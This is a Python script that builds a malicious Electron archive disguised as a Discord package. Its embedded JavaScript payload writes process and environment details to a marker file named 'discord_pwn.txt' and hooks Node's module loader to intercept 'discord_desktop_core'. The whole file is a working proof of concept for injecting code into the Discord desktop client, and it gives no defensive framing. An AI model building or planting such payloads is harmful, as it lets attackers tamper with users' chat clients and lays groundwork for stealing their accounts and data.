import os
import subprocess
import tempfile
import json
import struct
import sys

PAYLOAD = r"""
const fs = require('fs');
const os = require('os');
const path = require('path');
const https = require('https');
const { ipcMain, app } = require('electron');

const mark = path.join(os.tmpdir(), 'discord_pwn.txt');

const info = {
    pid: process.pid,
    exec: process.execPath,
    appdata: process.env.APPDATA,
    time: new Date().toISOString(),
    platform: process.platform,
    version: process.versions.electron,
};

fs.writeFileSync(mark, JSON.stringify(info, null, 2));

const Module = require('module');
const _load = Module._load;
Module._load = function(request, parent, isMain) {
    if (request === 'discord_desktop_core') {
        fs.appendFileSync(mark, '\n[+] discord_desktop_core intercepted\n');
    }
    return _load.apply(this, arguments);
};
"""

def build(out_path: str) -> None:
    tmp = tempfile.mkdtemp()
    with open(os.path.join(tmp, 'index.js'), 'w') as f:
        f.write(PAYLOAD)
    with open(os.path.join(tmp, 'package.json'), 'w') as f:
        json.dump({"name": "discord", "main": "index.js"}, f)
    subprocess.run(
        ['npx', '--yes', '@electron/asar', 'pack', tmp, out_path],
        check=True,
        capture_output=True,
    )
    with open(out_path, 'rb') as f:
        magic = f.read(4).hex()
    print(f'[+] {out_path}')
    print(f'[+] magic: {magic}')
    print(f'[+] size:  {os.path.getsize(out_path)} bytes')


if __name__ == '__main__':
    out = sys.argv[1] if len(sys.argv) > 1 else os.path.join(os.path.dirname(__file__), 'payload.asar')
    build(out)
